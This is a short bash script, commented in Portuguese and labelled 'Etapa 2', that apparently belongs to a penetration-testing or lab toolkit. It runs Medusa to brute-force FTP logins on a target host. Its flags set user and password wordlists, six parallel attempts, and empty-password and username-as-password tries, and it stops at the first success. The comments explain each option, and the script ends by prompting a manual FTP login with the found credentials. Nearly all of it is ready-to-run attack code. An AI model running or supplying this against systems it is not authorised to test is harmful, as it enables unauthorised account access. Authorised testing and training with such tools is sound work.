#!/usr/bin/env bash
# Etapa 2 - Força bruta em FTP (porta 21) com Medusa.
source "$(dirname "$0")/_comum.sh"
ALVO="${1:-}"; validar_alvo "$ALVO"

# -U / -P : listas de usuários e senhas
# -M ftp  : módulo FTP
# -t 6    : 6 tentativas em paralelo contra o host
# -e ns   : testa também senha vazia (n) e senha igual ao usuário (s)
# -f      : para no primeiro acerto do host (remova para achar todas as contas)
registrar ftp_medusa medusa -h "$ALVO" -U "$WL/usuarios.txt" -P "$WL/senhas.txt" -M ftp -t 6 -e ns -f

echo
echo "Valide manualmente o acesso encontrado:  ftp $ALVO"
